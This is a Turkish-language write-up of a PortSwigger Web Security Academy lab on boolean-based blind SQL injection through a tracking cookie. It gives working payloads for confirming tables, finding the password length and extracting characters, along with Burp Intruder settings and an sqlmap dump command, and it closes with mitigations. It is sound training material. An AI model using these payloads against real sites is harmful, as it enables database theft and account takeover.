# Blind SQL Injection: Conditional Responses ile Veri Çekme

**Platform:** PortSwigger Web Security Academy | **Zorluk:** Practitioner

## Özet

Analitik amaçlı kullanılan `TrackingId` cookie'si üzerinden blind SQL injection yapıldı; sorgu sonucu doğrudan görünmediği için sayfadaki `Welcome back` mesajının varlığı/yokluğu true/false göstergesi olarak kullanıldı, bu yöntemle `administrator` kullanıcısının parolası karakter karakter çıkarıldı ve giriş yapıldı.

## Zafiyet ve Tespit

İstek Burp Suite ile yakalandı, `TrackingId` cookie'sinin değeri sorguya filtrelenmeden eklendiği tespit edildi. Arka plandaki sorgunun şuna benzediği varsayıldı:

```sql
SELECT * FROM tracking WHERE id = 'TRACKING_ID_DEĞERİ'
```

Sonuçlar response'a yansımadığı (ne veri ne hata mesajı) için klasik UNION attack burada çalışmaz; ancak sorgu `true` döndüğünde sayfada `Welcome back` mesajı çıktığı fark edildi. Bu, boolean-based blind SQL injection için kullanılabilecek bir yan kanal (side channel) oluşturdu.

Doğrulama adımları:

```
TrackingId=xyz' AND '1'='1
```
→ `Welcome back` görünür (true)

```
TrackingId=xyz' AND '1'='2
```
→ `Welcome back` görünmez (false)

```
TrackingId=xyz' AND (SELECT 'a' FROM users LIMIT 1)='a
```
→ true, `users` tablosunun var olduğu doğrulandı

```
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator')='a
```
→ true, `administrator` kullanıcısının var olduğu doğrulandı

## Payload

**1) Parola uzunluğunu bulma** (`LENGTH` ile aralık daraltılarak):

```
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>N)='a
```

`N` değeri artırılarak (manuel ikili arama ile) condition'ın `false` olduğu sınır bulundu: parola tam **20 karakter**.

**2) Her karakteri tek tek çıkarma** (`SUBSTRING` ile, Burp Intruder kullanılarak):

```
TrackingId=xyz' AND (SELECT SUBSTRING(password,N,1) FROM users WHERE username='administrator')='§a§
```

- `N` konumu (offset) sabitlenip, `§a§` ile işaretlenen karakter Intruder'da `a-z` ve `0-9` (36 payload) ile sırayla denendi.
- Grep-Match ayarına `Welcome back` eklenerek hangi payload'ın `true` döndürdüğü (response'ta bu ifadenin bulunduğu, response length'inin de diğerlerinden farklı — 5591 vs 5530 — olduğu satır) tespit edildi.
- `N` değeri 1'den 20'ye kadar tek tek değiştirilip saldırı her seferinde tekrarlanarak parolanın tamamı karakter karakter çıkarıldı: `w3lit2bh8oh3sd0rwvxt`.

Bu parolayla login sayfasından `administrator` olarak giriş yapılarak lab tamamlandı.

## Alternatif / Otomasyon

Aynı işlem SQLMap ile otomatikleştirilebilir, kolon/tip tespiti, uzunluk ve karakter brute-force'u manuel yapmaya gerek kalmadan tek komutla yürütülebilirdi:

```bash
sqlmap -u "https://TARGET/filter?category=Accessories" \
  --cookie="TrackingId=xyz*; session=SESSION_DEĞERİ" \
  --technique=B \
  -D public -T users -C username,password --dump
```

`*` işareti SQLMap'e injection noktasını belirtir; `--technique=B` boolean-based blind tekniğini zorunlu kılar. Gerçek/profesyonel pentest senaryolarında manuel karakter-karakter çıkarma yerine bu yöntem tercih edilir; manuel yöntem burada tekniğin mantığını (boolean → length → substring) öğrenmek amacıyla uygulanmıştır.

## Etki ve Önlem

**Etki:** Sorgu sonucu veya hata mesajı doğrudan görünmese bile, uygulamanın davranışındaki ince farklar (bir mesajın görünüp görünmemesi, response uzunluğu/süresi gibi) veritabanından tam veri sızdırmak için yeterli bir yan kanal oluşturabilir. Bu teknikle herhangi bir tablodaki herhangi bir veri, otomatikleştirilmiş araçlarla kısa sürede çıkarılabilir.
**Önlem:** Parametreli sorgu kullanmak. Ayrıca uygulama davranışının (mesaj, response süresi, response boyutu) sorgu sonucuna göre farklılaşmaması, hata ve durum mesajlarının genel/standartlaştırılmış tutulması.
**Araçlar:** Burp Suite (Proxy, Repeater, Intruder), SQLMap (alternatif/otomasyon)
